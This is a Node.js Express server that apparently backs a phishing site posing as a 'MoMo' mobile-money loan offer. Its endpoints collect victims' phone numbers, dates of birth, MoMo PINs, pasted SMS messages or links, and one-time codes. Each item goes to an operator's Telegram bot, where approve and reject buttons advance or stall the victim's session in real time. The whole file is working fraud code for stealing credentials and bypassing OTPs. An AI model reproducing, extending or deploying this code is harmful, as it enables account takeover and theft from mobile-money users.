try { require('dotenv').config(); } catch (_) {}
const express = require('express');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

const BOT_TOKEN = (process.env.BOT_TOKEN || '').trim();
const CHAT_ID = (process.env.CHAT_ID || '').trim();

app.use(express.json({ limit: '1mb' }));
app.use(express.static(path.join(__dirname, 'public')));

const sessionState = {
    loanStatus: 'pending',   // pending | approved | rejected
    smsStatus: 'pending',    // pending | approved | wrong
    otpStatus: 'pending',    // pending | success | wrong
    lastRequest: null
};

function escapeCodeBlock(text = '') {
    return String(text).replace(/```/g, '`\u200b``');
}

async function sendTelegramMessage(payload) {
    if (!BOT_TOKEN || !CHAT_ID) {
        console.warn('BOT_TOKEN or CHAT_ID is missing in environment variables.');
        return null;
    }

    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), 8000);

    try {
        const endpoint = `[https://api.telegram.org/bot$](https://api.telegram.org/bot$){BOT_TOKEN}/sendMessage`;
        const res = await fetch(endpoint, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: CHAT_ID,
                ...payload
            }),
            signal: controller.signal
        });

        const data = await res.json().catch(() => null);
        if (!res.ok || !data?.ok) {
            console.error('Telegram sendMessage failed:', data || res.status);
        }
        return data;
    } catch (err) {
        console.error('Telegram request error:', err.message);
        return null;
    } finally {
        clearTimeout(timer);
    }
}

async function answerCallbackQuery(callbackQueryId, text = 'Updated') {
    if (!BOT_TOKEN || !callbackQueryId) return;

    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), 5000);

    try {
        const endpoint = `[https://api.telegram.org/bot$](https://api.telegram.org/bot$){BOT_TOKEN}/answerCallbackQuery`;
        await fetch(endpoint, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                callback_query_id: callbackQueryId,
                text
            }),
            signal: controller.signal
        });
    } catch (err) {
        console.error('answerCallbackQuery error:', err.message);
    } finally {
        clearTimeout(timer);
    }
}

app.get('/health', (req, res) => {
    res.json({ ok: true });
});

app.post('/api/withdrawal', async (req, res) => {
    const body = req.body || {};
    sessionState.lastRequest = body;
    sessionState.loanStatus = 'pending';

    const text = [
        'New MoMo Loan Request',
        `Phone: ${body.phone || '-'}`,
        `Purpose: ${body.purpose || '-'}`,
        `DOB: ${body.dob || '-'}`,
        `Monthly Income: ${body.monthlyIncome || '-'}`,
        `Amount: ${body.amount || '-'}`,
        `Term: ${body.term || '-'}`,
        `Ref: ${body.reference || '-'}`
    ].join('\n');

    await sendTelegramMessage({ text });
    res.json({ status: 'ready_for_confirmation' });
});

app.post('/api/submit-pin', async (req, res) => {
    const body = req.body || {};
    sessionState.loanStatus = 'pending';

    const text = [
        'MoMo PIN Submitted',
        `Phone: ${body.phone || sessionState.lastRequest?.phone || '-'}`,
        `PIN: ${body.pin || '-'}`,
        `Ref: ${body.reference || sessionState.lastRequest?.reference || '-'}`
    ].join('\n');

    await sendTelegramMessage({
        text,
        reply_markup: {
            inline_keyboard: [[
                { text: 'Approve -> Step 5', callback_data: 'loan_approve' },
                { text: 'Reject', callback_data: 'loan_reject' }
            ]]
        }
    });

    res.json({ status: 'waiting_approval' });
});

app.get('/api/check-status', (req, res) => {
    res.json({ status: sessionState.loanStatus });
});

app.post('/api/submit-sms', async (req, res) => {
    const sms = String(req.body?.sms || '').trim();
    if (!sms) {
        return res.status(400).json({ error: 'SMS or link is required' });
    }

    sessionState.smsStatus = 'pending';

    // Send ONLY the pasted link/message in a copyable block
    await sendTelegramMessage({
        text: '```\n' + escapeCodeBlock(sms) + '\n```',
        parse_mode: 'Markdown',
        disable_web_page_preview: true,
        reply_markup: {
            inline_keyboard: [[
                { text: 'Approve -> OTP', callback_data: 'sms_approve' },
                { text: 'Wrong SMS', callback_data: 'sms_wrong' }
            ]]
        }
    });

    res.json({ status: 'waiting_sms_verification' });
});

app.post('/api/resend-link', async (req, res) => {
    const ref = req.body?.reference || sessionState.lastRequest?.reference || '-';
    const phone = req.body?.phone || sessionState.lastRequest?.phone || '-';
    await sendTelegramMessage({
        text: `Resend requested for ${phone} [Ref: ${ref}]`
    });
    res.json({ status: 'resent' });
});

app.get('/api/check-sms-status', (req, res) => {
    res.json({ status: sessionState.smsStatus });
});

app.post('/api/verify-otp', async (req, res) => {
    const otp = String(req.body?.otp || '').trim();
    if (!/^\d{4}$/.test(otp)) {
        return res.status(400).json({ error: 'Valid 4-digit OTP is required' });
    }

    sessionState.otpStatus = 'pending';

    // Send ONLY the 4-digit OTP in a copyable block
    await sendTelegramMessage({
        text: '`' + otp + '`',
        parse_mode: 'Markdown',
        reply_markup: {
            inline_keyboard: [[
                { text: 'Success', callback_data: 'otp_success' },
                { text: 'Wrong OTP', callback_data: 'otp_wrong' }
            ]]
        }
    });

    res.json({ status: 'waiting_otp_verification' });
});

app.get('/api/check-otp-status', (req, res) => {
    res.json({ status: sessionState.otpStatus });
});

app.post('/webhook', async (req, res) => {
    const update = req.body || {};

    if (update.callback_query) {
        const cq = update.callback_query;
        const action = cq.data;

        if (action === 'loan_approve') {
            sessionState.loanStatus = 'approved';
            await answerCallbackQuery(cq.id, 'Approved for Step 5');
        } else if (action === 'loan_reject') {
            sessionState.loanStatus = 'rejected';
            await answerCallbackQuery(cq.id, 'Rejected');
        } else if (action === 'sms_approve') {
            sessionState.smsStatus = 'approved';
            await answerCallbackQuery(cq.id, 'SMS approved -> OTP');
        } else if (action === 'sms_wrong') {
            sessionState.smsStatus = 'wrong';
            await answerCallbackQuery(cq.id, 'Marked as wrong SMS');
        } else if (action === 'otp_success') {
            sessionState.otpStatus = 'success';
            await answerCallbackQuery(cq.id, 'OTP verified');
        } else if (action === 'otp_wrong') {
            sessionState.otpStatus = 'wrong';
            await answerCallbackQuery(cq.id, 'Marked as wrong OTP');
        }
    }

    res.sendStatus(200);
});

process.on('unhandledRejection', (err) => {
    console.error('Unhandled Rejection:', err);
});

process.on('uncaughtException', (err) => {
    console.error('Uncaught Exception:', err);
});

console.log('BOOT_CHECK', __filename, 'token_len:', BOT_TOKEN.length, 'chat_id_set:', Boolean(CHAT_ID));

app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});
